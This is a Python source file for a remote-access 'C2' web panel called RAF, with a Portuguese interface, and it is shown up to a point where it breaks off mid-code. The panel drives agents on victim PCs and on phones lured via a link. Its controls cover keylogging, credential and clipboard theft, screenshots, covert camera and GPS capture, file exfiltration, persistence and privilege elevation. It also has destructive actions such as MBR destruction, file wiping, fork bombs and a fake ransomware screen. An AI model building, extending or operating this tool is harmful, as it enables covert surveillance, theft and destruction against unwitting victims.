#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RAF web console -- the C2 from a browser.

    python web.py                 # C2 on :4444, panel on http://127.0.0.1:8080
    python web.py --agent         # also spawn a local agent so there is a session
    python web.py --token abc123  # require ?t=abc123 or X-Token header

Endpoints:
    GET  /                 panel
    GET  /api/sessions     session table
    GET  /api/frame        live JPEG frame
    POST /api/exec         {sid, op, args}
    POST /api/upload       {sid, path, data_b64}
    POST /api/agent        spawn a local agent
    GET  /loot/<file>      downloaded files / screenshots
"""

import argparse
import base64
import hashlib
import hmac
import json
import os
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import server as S
import mobile

LOOT = os.path.join(HERE, "loot")
MOB_OFF = mobile.MOB_OFFLINE_MSG

PAGE = r"""<!doctype html>
<html><head><meta charset="utf-8"><title>RAF C2</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#0a0e13;color:#c9d7e6;font:13px/1.5 ui-monospace,Consolas,monospace;height:100vh;display:flex;overflow:hidden}
#side{width:290px;border-right:1px solid #1d2a38;display:flex;flex-direction:column;background:#0d131b}
#main{flex:1;display:flex;flex-direction:column;min-width:0}
h1{font-size:11px;letter-spacing:.2em;text-transform:uppercase;color:#5c7285;padding:12px 14px;margin:0;border-bottom:1px solid #1d2a38;font-weight:600}
#title{display:flex;justify-content:space-between;align-items:center;gap:10px}
#sessions{overflow:auto;flex:1}
.sess{padding:9px 14px;border-bottom:1px solid #141d27;cursor:pointer;border-left:3px solid transparent}
.sess:hover{background:#111b26}
.sess.on{background:#0f2231;border-left-color:#38bdf8}
.sess b{color:#38bdf8}
.sess small{display:block;color:#5c7285;font-size:11px}
.sess.dead b{color:#7f93a6}
.sess.dead small{color:#e06c75}
.livewrap{position:relative;margin-top:8px;border:1px solid #1d2a38;background:#000;max-width:100%;line-height:0;overflow:hidden}
.livewrap img{display:block;width:100%;height:auto;min-height:140px;object-fit:contain;background:#000}
.livebadge{position:absolute;left:8px;top:8px;max-width:calc(100% - 16px);background:rgba(8,13,19,.84);
  border:1px solid #1d2a38;color:#25f4ee;font-size:11px;line-height:1.4;padding:4px 9px;border-radius:99px;
  white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.livebadge.off{color:#ffb86b;border-color:#5a3a1a}
.err{padding:14px;color:#f87171;font-size:12px;line-height:1.6}
.empty{padding:14px;color:#5c7285;font-size:12px;line-height:1.6}
#sidefoot{padding:10px;border-top:1px solid #1d2a38}
#out{flex:1;overflow:auto;padding:14px;white-space:pre-wrap;word-break:break-word;color:#a9bccf;min-height:120px}
#out .err{color:#f87171}
#out .cmd{color:#38bdf8}
#panel{display:flex;flex-wrap:wrap;gap:7px 16px;padding:9px 10px;border-top:1px solid #1d2a38;background:#0b1119}
.grp{display:flex;flex-wrap:wrap;gap:5px;align-items:center;max-width:100%}
.grp>span{color:#4d6275;font-size:9px;letter-spacing:.16em;text-transform:uppercase;margin-right:1px}
button{background:#152232;border:1px solid #1d2a38;color:#9fb3c8;padding:8px 11px;font:inherit;border-radius:4px;cursor:pointer}
button:hover{border-color:#38bdf8;color:#38bdf8}
.grp button{padding:4px 8px;font-size:11px}
#newagent{width:100%}
#bar{display:flex;gap:6px;padding:10px;border-top:1px solid #1d2a38;background:#101823}
input[type=text]{flex:1;min-width:200px;background:#080d13;border:1px solid #1d2a38;color:#c9d7e6;padding:9px 11px;font:inherit;border-radius:4px;outline:none}
input[type=text]:focus{border-color:#38bdf8}
.pill{font-size:11px;padding:1px 8px;border-radius:99px;background:#152232;color:#5c7285}
#tabs{display:flex;gap:4px;padding:8px 10px 0;background:#0b1119;border-top:1px solid #1d2a38}
#tabs .tab{background:#0d161f;border:1px solid #1d2a38;border-bottom:0;color:#5c7285;padding:6px 16px;font:inherit;font-size:11px;letter-spacing:.1em;text-transform:uppercase;border-radius:5px 5px 0 0;cursor:pointer}
#tabs .tab:hover{color:#9fb3c8;border-color:#38bdf8}
#tabs .tab.on{background:#0f2231;color:#38bdf8;border-color:#1d2a38}
#panel{border-top:0}
#panel.pcview .grp.mob{display:none}
#panel.mobview .grp:not(.mob){display:none}
</style></head><body>
<div id="side">
  <h1>RAF // alvos</h1>
  <div id="sessions"></div>
  <div id="sidefoot"><button id="newagent">+ agente local</button></div>
</div>
<div id="main">
  <h1 id="title"><span id="who">nenhuma sessão</span><span class="pill" id="state">idle</span></h1>
  <div id="out">selecione uma sessão à esquerda</div>
  <div id="tabs"><button type="button" class="tab on" id="tabpc">ataque pc</button><button type="button" class="tab" id="tabmob">ataque mobile</button></div>
  <div id="panel" class="pcview">
    <div class="grp"><span>recon</span>
      <button data-act="info">info</button>
      <button data-act="ls">ls</button>
      <button data-act="pwd">pwd</button>
      <button data-act="ps">processos</button>
      <button data-act="clipget">clipboard</button>
      <button data-act="shot">screenshot</button>
    </div>
    <div class="grp"><span>tela</span>
      <button data-act="live">tela ao vivo</button>
      <button data-act="placa">placa</button>
      <button data-act="placaoff">fechar placa</button>
      <button data-act="msg">mensagem</button>
      <button data-act="wall">papel de parede</button>
    </div>
    <div class="grp"><span>input</span>
      <button data-act="kstart">keylog on</button>
      <button data-act="kdump">keylog dump</button>
      <button data-act="kstop">keylog off</button>
      <button data-act="clipset">set clipboard</button>
    </div>
    <div class="grp"><span>arquivos</span>
      <button data-act="get">baixar</button>
      <button data-act="put">enviar</button>
    </div>
    <div class="grp"><span>sistema</span>
      <button data-act="kill">matar pid</button>
      <button data-act="sleep">sleep</button>
      <button data-act="reboot">reiniciar</button>
      <button data-act="shutdown">desligar</button>
      <button data-act="power">power</button>
    </div>
    <div class="grp"><span>abrir sites (alvo)</span>
      <button data-act="t_site">abrir site</button>
      <button data-act="t_xv">xvideos</button>
      <button data-act="t_yt">youtube</button>
      <button data-act="t_site_kiosk">quiosque</button>
      <button data-act="t_popup">popup x N</button>
      <button data-act="t_rick">rickroll</button>
    </div>
    <div class="grp"><span>troll</span>
      <button data-act="t_cursor">cursor off</button>
      <button data-act="t_lock">trava mouse</button>
      <button data-act="t_shake">tremer</button>
      <button data-act="t_swap">inverter</button>
      <button data-act="t_block">bloquear</button>
      <button data-act="t_tray">bandeja</button>
      <button data-act="t_monitor">monitor off</button>
      <button data-act="t_beep">som</button>
      <button data-act="t_taskbar">taskbar</button>
      <button data-act="t_scare">susto</button>
    </div>
    <div class="grp"><span>troll 2</span>
      <button data-act="t_flip">tela de cabeça</button>
      <button data-act="t_spin">girar 90</button>
      <button data-act="t_normal">endireitar</button>
      <button data-act="t_caps">capslock</button>
      <button data-act="t_siren">sirene</button>
      <button data-act="t_volume">volume max</button>
      <button data-act="t_bsod">tela azul</button>
      <button data-act="t_blackout">tela preta</button>
      <button data-act="t_update">falso update</button>
    </div>
    <div class="grp"><span>troll 3</span>
      <button data-act="t_fix">reverter tudo</button>
      <button data-act="t_wall">papel de parede</button>
      <button data-act="t_wall_ok">papel ok</button>
      <button data-act="t_icons">ícones</button>
      <button data-act="t_cursor_big">cursor gigante</button>
      <button data-act="t_cursor_ok">cursor ok</button>
      <button data-act="t_mouse_fast">mouse louco</button>
      <button data-act="t_mouse_ok">mouse ok</button>
      <button data-act="t_wshake">tremer janela</button>
      <button data-act="t_notepad">notepads</button>
      <button data-act="t_clip_garbage">clipboard lixo</button>
    </div>
    <div class="grp"><span>troll 4</span>
      <button data-act="t_speak">falar</button>
      <button data-act="t_type">digitar sozinho</button>
      <button data-act="t_wheel">roda louca</button>
      <button data-act="t_wheel_ok">roda ok</button>
      <button data-act="t_cd">gaveta cd</button>
      <button data-act="t_saver">protetor de tela</button>
      <button data-act="t_cmd_storm">enxurrada cmd</button>
      <button data-act="t_fakedel">excluindo...</button>
      <button data-act="t_ransom">ransomware falso</button>
    </div>
    <div class="grp"><span>estresse (hardware)</span>
      <button data-act="t_cpu">cpu 100%</button>
      <button data-act="t_ram">encher ram</button>
      <button data-act="t_ram_bomb">bomba ram</button>
      <button data-act="t_disk">encher disco</button>
      <button data-act="t_heat">esquentar</button>
      <button data-act="t_stress_all">tudo junto</button>
      <button data-act="t_stress_stop">parar</button>
    </div>
    <div class="grp"><span>ataque (kill)</span>
      <button data-act="a_bsod">crash kernel</button>
      <button data-act="a_killwin">matar windows</button>
      <button data-act="a_freeze">congelar input</button>
      <button data-act="a_net">matar rede</button>
      <button data-act="a_diskfull">encher disco</button>
      <button data-act="a_fork">fork bomb</button>
      <button data-act="a_oom">esgotar ram</button>
      <button data-act="a_reboot">reiniciar</button>
      <button data-act="a_off">desligar</button>
      <button data-act="a_loop">loop de boot</button>
      <button data-act="a_noboot">sem boot</button>
      <button data-act="a_mbr">destruir mbr</button>
      <button data-act="a_wipe">apagar arquivos</button>
      <button data-act="a_black">tela preta fixa</button>
    </div>
    <div class="grp"><span>persistência</span>
      <button data-act="persist">persistir</button>
      <button data-act="unpersist">remover</button>
    </div>
    <div class="grp"><span>defesa</span>
      <button data-act="stealth">status</button>
      <button data-act="elevate">elevar</button>
      <button data-act="lockdown">travar</button>
      <button data-act="unkillable">matar? off</button>
      <button data-act="log">log do alvo</button>
    </div>
    <div class="grp"><span>sessão</span>
      <button data-act="bcast">broadcast</button>
      <button data-act="close">desconectar</button>
      <button data-act="ver">versao</button>
      <button data-act="getexe">baixar exe</button>
      <button data-act="selfdestruct">autodestruir</button>
    </div>
    <div class="grp mob"><span>mobile &middot; recon</span>
      <button data-act="m_info">info</button>
      <button data-act="m_creds">creds</button>
      <button data-act="m_keys">keylog</button>
      <button data-act="m_clip">clipboard</button>
      <button data-act="m_gps">GPS</button>
    </div>
    <div class="grp mob"><span>mobile &middot; ao vivo</span>
      <button data-act="m_live">tela ao vivo</button>
      <button data-act="m_shot">screenshot</button>
      <button data-act="m_cam">c&acirc;mera (rosto)</button>
      <button data-act="m_camback">c&acirc;mera traseira</button>
    </div>
    <div class="grp mob"><span>mobile &middot; ataque</span>
      <button data-act="m_msg">mensagem</button>
      <button data-act="m_placa">placa</button>
      <button data-act="m_placaoff">fechar placa</button>
      <button data-act="m_vibrate">vibrar</button>
      <button data-act="m_vibstrong">vibrar forte</button>
      <button data-act="m_torch">lanterna</button>
      <button data-act="m_strobe">estrobosc&oacute;pio</button>
      <button data-act="m_open">abrir URL</button>
      <button data-act="m_wake">wake</button>
      <button data-act="m_exit">encerrar</button>
    </div>
  </div>
  <div id="bar">
    <input id="cmd" type="text" placeholder="comando livre  ·  whoami, dir, ipconfig, tasklist..." autocomplete="off">
    <button id="run">rodar</button>
  </div>
</div>
<input id="file" type="file" style="display:none">
<script>
const TOKEN = new URLSearchParams(location.search).get('t') || '';
let cur = null, SESSIONS = [], liveOn = false, liveTimer = null, liveAbort = null,
    liveImg = null, liveWrap = null, liveStat = null, liveFails = 0, liveGen = 0,
    liveFacing = 'user', liveFt = '', liveFresh = false;

const $ = id => document.getElementById(id);
const out = $('out');
const CMD_PH = $('cmd').placeholder;
const CMD_PH_MOB = 'celular: info, screen/tela, screenshot, cam, gps, clip, creds, keylog, msg <txt>, placa <txt> | placa off, vibrate 2000, torch on|off|strobe, open <url>, wake, exit';
let TAB = 'pc';
function showTab(t) {
  const ismob = t === 'mob';
  TAB = ismob ? 'mob' : 'pc';
  $('panel').className = ismob ? 'mobview' : 'pcview';
  $('tabpc').className = 'tab' + (ismob ? '' : ' on');
  $('tabmob').className = 'tab' + (ismob ? ' on' : '');
  $('cmd').placeholder = ismob ? CMD_PH_MOB : CMD_PH;
}
function mobMode(s) { showTab(s && s.transport === 'celular' ? 'mob' : 'pc'); }
function bestMobile() {
  const m = SESSIONS.filter(s => s.transport === 'celular');
  if (!m.length) return null;
  m.sort((a, b) => (b.alive ? 1 : 0) - (a.alive ? 1 : 0) || a.seen - b.seen);
  return m[0];
}
function updateHead() {
  const s = cur && SESSIONS.find(x => x.id === cur);
  $('who').textContent = s ? (s.id + ' - ' + s.user + '@' + s.host) : 'nenhuma sessao';
  $('state').textContent = s ? (s.alive ? (s.transport === 'celular' ? 'online' : 'live') : 'offline') : 'idle';
}
function selectSession(id) {
  const s = SESSIONS.find(x => x.id === id);
  if (!s) return false;
  if (liveOn) liveStop('tela ao vivo: off (sessao trocada)');
  cur = s.id;
  mobMode(s);
  updateHead();
  refresh();
  return true;
}
function ensureMob() {
  const c = cur && SESSIONS.find(x => x.id === cur);
  if (c && c.transport === 'celular') return true;
  const m = bestMobile();
  if (!m) { log('! nenhuma sessao de celular no painel ainda (abra o link /m?k=... no aparelho)', 'err'); return false; }
  selectSession(m.id);
  return true;
}
function mobExec(op, args, label) {
  if (!ensureMob()) return;
  const c = cur && SESSIONS.find(x => x.id === cur);
  if (c && c.transport === 'celular' && !c.alive) {
    log('$ ' + (label || op), 'cmd');
    log('! celular offline — reabra a isca no aparelho. O cartao continua aqui e reconecta sozinho.', 'err');
    return;
  }
  return exec(op, args, label);
}
$('tabpc').onclick = () => showTab('pc');
$('tabmob').onclick = () => {
  const c = cur && SESSIONS.find(x => x.id === cur);
  if (!c || c.transport !== 'celular') {
    const m = bestMobile();
    if (m) selectSession(m.id);
    else log('! nenhuma sessao de celular no painel ainda (abra o link /m?k=... no aparelho)', 'err');
  }
  showTab('mob');
};

function log(line, cls) {
  const d = document.createElement('div');
  if (cls) d.className = cls;
  d.textContent = line;
  out.appendChild(d);
  out.scrollTop = out.scrollHeight;
}

async function api(path, body) {
  const opt = body
    ? {method:'POST', headers:{'Content-Type':'application/json','X-Token':TOKEN}, body:JSON.stringify(body)}
    : {headers:{'X-Token':TOKEN}};
  const url = path + (TOKEN ? (path.includes('?') ? '&' : '?') + 't=' + TOKEN : '');
  const r = await fetch(url, opt);
  return r.json();
}

let errShown = false;

function showErr(msg) {
  if (errShown) return;
  errShown = true;
  const box = $('sessions');
  box.textContent = '';
  const d = document.createElement('div');
  d.className = 'err';
  d.textContent = msg;
  box.appendChild(d);
  const inp = document.createElement('input');
  inp.type = 'text';
  inp.placeholder = 'cole o token aqui';
  inp.style.cssText = 'margin:8px 14px;width:calc(100% - 28px);background:#080d13;' +
    'border:1px solid #1d2a38;color:#c9d7e6;padding:7px 9px;font:inherit;border-radius:4px;outline:none';
  const btn = document.createElement('button');
  btn.textContent = 'entrar';
  btn.style.cssText = 'margin:0 14px 10px;padding:6px 14px';
  btn.onclick = () => {
    const v = inp.value.trim();
    if (v) location.href = '/?t=' + encodeURIComponent(v);
  };
  inp.onkeydown = e => { if (e.key === 'Enter') btn.onclick(); };
  box.appendChild(inp);
  box.appendChild(btn);
}

const MOB_KEY = 'raf_mobs_v1';
function mobCacheLoad() {
  try { return JSON.parse(localStorage.getItem(MOB_KEY) || '[]') || []; } catch (e) { return []; }
}
/* celular nunca some do painel: o que ja foi visto fica guardado no
   localStorage e continua listado (offline) mesmo se o servidor reiniciar */
function mergeMobCache(list) {
  const now = Math.floor(Date.now() / 1000);
  const cache = mobCacheLoad();
  const have = {};
  list.forEach(s => { have[s.id] = true; });
  const out = list.slice();
  cache.forEach(c => {
    if (c && c.id && !have[c.id] && c.transport === 'celular') {
      out.push({id: c.id, addr: c.addr || '?', host: c.host || 'celular',
                user: c.user || 'celular', os: c.os || 'navegador', admin: false,
                ip: c.ip || '?', alive: false,
                seen: Math.max(0, now - (c.ts || now)), transport: 'celular'});
    }
  });
  const saved = {}, arr = [];
  out.filter(s => s.transport === 'celular').forEach(s => {
    saved[s.id] = {id: s.id, addr: s.addr, host: s.host, user: s.user, os: s.os,
                   ip: s.ip, transport: 'celular',
                   ts: s.alive ? now : (now - (s.seen || 0))};
  });
  cache.forEach(c => { if (c && c.id && !saved[c.id]) saved[c.id] = c; });
  Object.keys(saved).forEach(k => arr.push(saved[k]));
  try { localStorage.setItem(MOB_KEY, JSON.stringify(arr.slice(-60))); } catch (e) {}
  return out;
}

let lastSig = '';
async function refresh() {
  let j;
  try { j = await api('/api/sessions'); }
  catch (e) { showErr('sem conexao com o painel'); return; }
  if (!j || !Array.isArray(j.sessions)) {
    showErr('TOKEN AUSENTE OU INVALIDO \u2014 abra com ?t=SEU_TOKEN na barra de endereco');
    return;
  }
  SESSIONS = mergeMobCache(j.sessions);
  errShown = false;
  /* primeira carga / sessao sumiu: ja seleciona o melhor celular */
  if (!cur || !SESSIONS.find(x => x.id === cur)) {
    const m = bestMobile();
    if (m) { cur = m.id; mobMode(m); }
  }
  updateHead();
  /* so redesenha a lista quando algo mudou de verdade (evita piscar/atrapalhar clique) */
  const sig = JSON.stringify(SESSIONS.map(s => [s.id, s.user, s.host, s.alive,
    s.transport, s.admin, s.addr, s.os, s.alive ? 0 : s.seen])) + '|' + cur;
  if (sig === lastSig) return;
  lastSig = sig;
  const box = $('sessions');
  box.textContent = '';
  if (!SESSIONS.length) {
    const d = document.createElement('div');
    d.className = 'empty';
    d.textContent = 'nenhum agente conectado \u2014 clique em "+ agente local" abaixo';
    box.appendChild(d);
  }
  SESSIONS.forEach(s => {
    const isMob = s.transport === 'celular';
    const d = document.createElement('div');
    d.className = 'sess' + (cur === s.id ? ' on' : '') + (s.alive ? '' : ' dead');
    const b = document.createElement('b');
    b.textContent = s.id;
    d.appendChild(b);
    d.appendChild(document.createTextNode('  ' + s.user + '@' + s.host));
    const sm = document.createElement('small');
    let st;
    if (s.alive) st = isMob ? 'online' : (s.seen > 8 ? 'online (' + s.seen + 's)' : 'online');
    else st = isMob ? ('OFFLINE ha ' + s.seen + 's \u2014 reabra a isca no celular') : 'offline';
    sm.textContent = s.addr + ' \u00b7 ' + s.os + ' \u00b7 ' + (s.admin ? 'admin' : 'user') +
                     ' \u00b7 ' + (s.transport || 'tcp') + ' \u00b7 ' + st;
    d.appendChild(sm);
    d.onclick = () => selectSession(s.id);
    box.appendChild(d);
  });
}

async function exec(op, args, label) {
  if (!cur) { log('! selecione uma sessão', 'err'); return; }
  $('state').textContent = 'busy';
  log('$ ' + (label || op), 'cmd');
  try {
    const j = await api('/api/exec', {sid: cur, op: op, args: args || {}});
    if (!j.ok) log('! ' + (j.out || 'erro'), 'err');
    else if (j.out) log(j.out);
    if (j.url) {
      log('salvo -> ' + j.url);
      if (/\.(bmp|png|jpg|jpeg)$/i.test(j.url)) {
        const img = document.createElement('img');
        img.src = j.url + (TOKEN ? '?t=' + TOKEN : '');
        img.style.cssText = 'max-width:100%;border:1px solid #1d2a38;margin-top:8px;display:block';
        out.appendChild(img);
      }
    }
  } catch (e) { log('! ' + e, 'err'); }
  $('state').textContent = 'ready';
}

function liveSetStat(txt, cls) {
  if (!liveStat) return;
  liveStat.textContent = txt;
  liveStat.className = 'livebadge' + (cls ? ' ' + cls : '');
}
function liveStop(msg) {
  liveOn = false;
  liveGen++;
  if (liveTimer) { clearTimeout(liveTimer); liveTimer = null; }
  if (liveAbort) { try { liveAbort.abort(); } catch (e) {} liveAbort = null; }
  if (liveImg) {
    if (liveImg.dataset && liveImg.dataset.url) URL.revokeObjectURL(liveImg.dataset.url);
    if (liveImg.parentNode) liveImg.parentNode.removeChild(liveImg);
    liveImg = null;
  }
  if (liveWrap) {
    if (liveWrap.parentNode) liveWrap.parentNode.removeChild(liveWrap);
    liveWrap = null;
  }
  liveStat = null; liveFt = ''; liveFails = 0; liveFresh = false;
  if (msg) log(msg);
}
function setCamFacing(f) {
  liveFacing = f === 'environment' ? 'environment' : 'user';
  liveFt = ''; liveFresh = false;
  const nome = liveFacing === 'environment' ? 'traseira' : 'do rosto';
  if (liveOn) {
    if (liveAbort) { try { liveAbort.abort(); } catch (e) {} }
    liveSetStat('trocando para c\u00e2mera ' + nome + '...', '');
    log('c\u00e2mera: ' + nome);
  } else {
    mobExec('cam', {facing: liveFacing}, 'c\u00e2mera ' + nome + ' (celular)');
  }
}
function toggleLive() {
  if (liveOn) { liveStop('tela ao vivo: off'); return; }
  if (!ensureMob()) return;
  const c = SESSIONS.find(x => x.id === cur);
  if (!c) { log('! selecione uma sess\u00e3o', 'err'); return; }
  const sid = cur;
  liveOn = true; liveFails = 0; liveFt = ''; liveFresh = false; liveGen++; liveAbort = null;
  const myGen = liveGen;
  liveWrap = document.createElement('div');
  liveWrap.className = 'livewrap';
  liveImg = document.createElement('img');
  liveImg.alt = 'tela ao vivo';
  liveStat = document.createElement('div');
  liveStat.className = 'livebadge';
  liveWrap.appendChild(liveImg);
  liveWrap.appendChild(liveStat);
  out.appendChild(liveWrap);
  liveSetStat(c.alive ? 'conectando c\u00e2mera...' : 'celular offline \u2014 aguardando reconectar...', c.alive ? '' : 'off');
  log('tela ao vivo: on (c\u00e2mera ' + (liveFacing === 'environment' ? 'traseira' : 'do rosto') + ')');
  let paintTimes = [];
  const stillLive = () => liveOn && liveGen === myGen && cur === sid;
  const paint = (blob) => {
    if (!stillLive()) return;
    const url = URL.createObjectURL(blob);
    const probe = new Image();
    probe.onload = () => {
      if (!stillLive()) { URL.revokeObjectURL(url); return; }
      const old = liveImg.dataset.url || '';
      liveImg.src = url;
      liveImg.dataset.url = url;
      if (old) URL.revokeObjectURL(old);
      const now = performance.now();
      paintTimes.push(now);
      while (paintTimes.length && now - paintTimes[0] > 3000) paintTimes.shift();
      const fps = paintTimes.length > 1
        ? (paintTimes.length - 1) / Math.max(0.4, (paintTimes[paintTimes.length - 1] - paintTimes[0]) / 1000) : 0;
      liveFails = 0;
      liveSetStat('ao vivo' + (fps ? ' \u00b7 ' + fps.toFixed(0) + ' fps' : '') + ' \u00b7 ' +
                  (liveFacing === 'environment' ? 'traseira' : 'rosto'), '');
    };
    probe.onerror = () => { URL.revokeObjectURL(url); liveFails++; liveSetStat('quadro inv\u00e1lido \u2014 tentando...', 'off'); };
    probe.src = url;
  };
  let idle = 0;
  const schedule = (ms) => {
    if (!stillLive()) return;
    if (liveTimer) clearTimeout(liveTimer);
    liveTimer = setTimeout(tick, ms);
  };
  const tick = async () => {
    if (!stillLive()) return;
    const wantFacing = liveFacing;
    const reqFresh = liveFresh;
    const ac = (typeof AbortController !== 'undefined') ? new AbortController() : null;
    liveAbort = ac;
    try {
      const url = '/api/frame?sid=' + encodeURIComponent(sid) +
        (TOKEN ? '&t=' + TOKEN : '') +
        '&kind=cam&facing=' + encodeURIComponent(wantFacing) +
        (liveFt ? '&ft=' + encodeURIComponent(liveFt) : '') +
        (reqFresh ? '&fresh=1' : '') +
        '&w=1280&q=65&_=' + Date.now();
      const r = await fetch(url, ac ? {cache: 'no-store', signal: ac.signal} : {cache: 'no-store'});
      if (ac) liveAbort = null;
      if (!stillLive()) return;
      if (wantFacing !== liveFacing) { liveFt = ''; idle = 0; schedule(10); return; }
      if (r.status === 204) {
        idle++;
        liveFt = ''; liveFresh = true;
        const curS = SESSIONS.find(x => x.id === sid);
        if (curS && !curS.alive) liveSetStat('celular offline \u2014 aguardando reconectar...', 'off');
        else liveSetStat(idle > 1 ? 'aguardando c\u00e2mera...' : 'ao vivo \u00b7 renovando c\u00e2mera...', '');
        schedule(idle > 1 ? 120 : 20);
        return;
      }
      if (r.ok) {
        const nft = r.headers.get('X-Frame-Ts') || '';
        paint(await r.blob());
        if (nft) liveFt = nft;
        idle = 0; liveFails = 0; liveFresh = false;
        schedule(15);
        return;
      }
      let j = null;
      try { j = await r.json(); } catch (e) {}
      const msg = (j && j.out) || ('erro ' + r.status);
      const off = r.status === 404 || /offline|unavailable/i.test(msg);
      idle = 0; liveFresh = false;
      if (off) {
        liveFt = '';
        liveSetStat('celular offline \u2014 aguardando reconectar...', 'off');
        schedule(1500);
      } else {
        liveFails++;
        liveSetStat(/negad|autoriz|permis/i.test(msg) ? msg : ('reconectando c\u00e2mera... (' + msg + ')'), 'off');
        if (liveFails <= 3) log('! tela: ' + msg, 'err');
        schedule(2500);
      }
    } catch (e) {
      if (ac && liveAbort === ac) liveAbort = null;
      if (!stillLive()) return;
      liveFresh = false;
      if (e && e.name === 'AbortError') { schedule(10); return; }
      liveFails++;
      liveSetStat('aguardando celular reconectar...', 'off');
      schedule(1500);
    }
  };
  tick();
}

const ask = (msg, def) => { const v = prompt(msg, def || ''); return v === null ? null : v; };

const ACT = {
  m_info:   () => mobExec('info', {}, 'info (celular)'),
  m_live:   () => toggleLive(),
  m_shot:   () => mobExec('screenshot', {}, 'screenshot (celular)'),
  m_cam:    () => setCamFacing('user'),
  m_camback:() => setCamFacing('environment'),
  m_gps:    () => mobExec('gps', {}, 'gps (celular)'),
  m_clip:   () => mobExec('clip', {}, 'clipboard (celular)'),
  m_creds:  () => mobExec('creds', {}, 'creds (celular)'),
  m_keys:   () => mobExec('keylog', {}, 'keylog (celular)'),
  m_msg:    () => { const t = ask('mensagem na tela do celular'); if (t) mobExec('msg', {text:t}, 'msg (celular)'); },
  m_placa:  () => { const t = ask('texto da placa no celular', 'VOCE FOI HACKEADO'); if (t) mobExec('placa', {text:t, seconds:0, bg:'#000000', fg:'#ff2d2d'}, 'placa (celular)'); },
  m_placaoff: () => mobExec('placa', {action:'off'}, 'fechar placa (celular)'),
  m_vibrate:() => { const s = ask('vibrar por quantos ms', '1500'); if (s !== null) mobExec('vibrate', {ms: parseInt(s) || 1500}, 'vibrar ' + s + 'ms'); },
  m_vibstrong:() => mobExec('vibrate', {pattern:[400,150,400,150,400,150,600,150,600,150,600]}, 'vibrar forte (padrao)'),
  m_torch:  () => { const s = ask('lanterna: on | off', 'on'); if (s) mobExec('torch', {state: s.trim()}, 'lanterna ' + s); },
  m_strobe: () => { const s = ask('lanterna piscando por quantos segundos', '6'); if (s !== null) mobExec('torch', {state:'strobe', seconds: parseInt(s) || 6}, 'estroboscopio ' + s + 's'); },
  m_open:   () => { const u = ask('URL para abrir no celular'); if (u) mobExec('open', {url: u}, 'abrir ' + u); },
  m_wake:   () => mobExec('wake', {}, 'wake (celular)'),
  m_exit:   () => { if (confirm('encerrar a sessao do celular ' + cur + '? (para a tela/camera no aparelho)')) mobExec('exit', {}, 'encerrar (celular)'); },
  info:     () => exec('sysinfo', {}, 'info'),
  ls:       () => { const p = ask('pasta (vazio = atual)'); if (p !== null) exec('ls', {path: p || null}, 'ls ' + p); },
  pwd:      () => exec('pwd', {}, 'pwd'),
  ps:       () => exec('ps', {}, 'processos'),
  clipget:  () => exec('clip', {action:'get'}, 'clipboard'),
  clipset:  () => { const t = ask('texto para o clipboard do alvo'); if (t !== null) exec('clip', {action:'set', text:t}, 'set clipboard'); },
  shot:     () => exec('screenshot', {}, 'screenshot'),
  live:     () => toggleLive(),
  placa:    () => { const t = ask('texto da placa', 'VOCE FOI HACKEADO'); if (t) exec('placa', {text:t, seconds:0, bg:'#000000', fg:'#ff2d2d'}, 'placa'); },
  placaoff: () => exec('placa', {action:'off'}, 'fechar placa'),
  msg:      () => { const t = ask('mensagem para a vítima'); if (t) exec('msg', {text:t}, 'mensagem'); },
  t_cursor: () => { const s = ask('segundos com o cursor escondido', '30'); if (s !== null) exec('troll', {action:'cursor', seconds: parseInt(s) || 30}, 'cursor off ' + s + 's'); },
  t_lock:   () => { const s = ask('segundos com o mouse travado no lugar', '20'); if (s !== null) exec('troll', {action:'lock', seconds: parseInt(s) || 20}, 'trava mouse ' + s + 's'); },
  t_shake:  () => { const s = ask('segundos tremendo o cursor', '6'); if (s !== null) exec('troll', {action:'shake', seconds: parseInt(s) || 6}, 'tremer ' + s + 's'); },
  t_swap:   () => exec('troll', {action:'swap'}, 'inverter botões do mouse'),
  t_block:  () => { const s = ask('segundos com teclado+mouse bloqueados', '8'); if (s !== null) exec('troll', {action:'block', seconds: parseInt(s) || 8}, 'bloquear ' + s + 's'); },
  t_tray:   () => { const a = ask('bandeja: open | close', 'open'); if (a) exec('troll', {action:'tray', state:a}, 'bandeja ' + a); },
  t_monitor:() => exec('troll', {action:'monitor'}, 'monitor off'),
  t_beep:   () => exec('troll', {action:'beep', seconds:3}, 'som'),
  t_taskbar:() => { const a = ask('taskbar: hide | show', 'hide'); if (a) exec('troll', {action: a === 'show' ? 'taskbar_show' : 'taskbar'}, 'taskbar ' + a); },
  t_scare:  () => { const s = ask('segundos de susto (cursor escondido + tremor + erro falso)', '8'); if (s !== null) exec('troll', {action:'susto', seconds: parseInt(s) || 8}, 'susto ' + s + 's'); },
  t_flip:   () => { const s = ask('segundos com a tela de cabeça pra baixo (0 = fixo)', '20'); if (s !== null) exec('troll', {action:'flip', seconds: (s === '' ? 20 : (parseInt(s) || 0))}, 'tela de cabeça'); },
  t_spin:   () => { const s = ask('segundos com a tela girada 90° (0 = fixo)', '20'); if (s !== null) exec('troll', {action:'spin', seconds: (s === '' ? 20 : (parseInt(s) || 0))}, 'tela 90°'); },
  t_normal: () => exec('troll', {action:'normal'}, 'endireitar'),
  t_caps:   () => { const s = ask('segundos com o CapsLock travado ligado', '60'); if (s !== null) exec('troll', {action:'caps', seconds: parseInt(s) || 60}, 'capslock ' + s + 's'); },
  t_siren:  () => { const s = ask('segundos de sirene', '10'); if (s !== null) exec('troll', {action:'siren', seconds: parseInt(s) || 10}, 'sirene ' + s + 's'); },
  t_volume: () => exec('troll', {action:'volume_max'}, 'volume no máximo'),
  t_bsod:   () => { const s = ask('segundos de tela azul falsa', '25'); if (s !== null) exec('troll', {action:'bsod', seconds: parseInt(s) || 25}, 'tela azul ' + s + 's'); },
  t_blackout: () => { const s = ask('segundos de tela preta', '10'); if (s !== null) exec('troll', {action:'blackout', seconds: parseInt(s) || 10}, 'tela preta ' + s + 's'); },
  t_update: () => { const s = ask('segundos de "atualizando o Windows" falso', '30'); if (s !== null) exec('troll', {action:'fake_update', seconds: parseInt(s) || 30}, 'falso update ' + s + 's'); },
  t_fix:    () => exec('troll', {action:'fix'}, 'reverter tudo'),
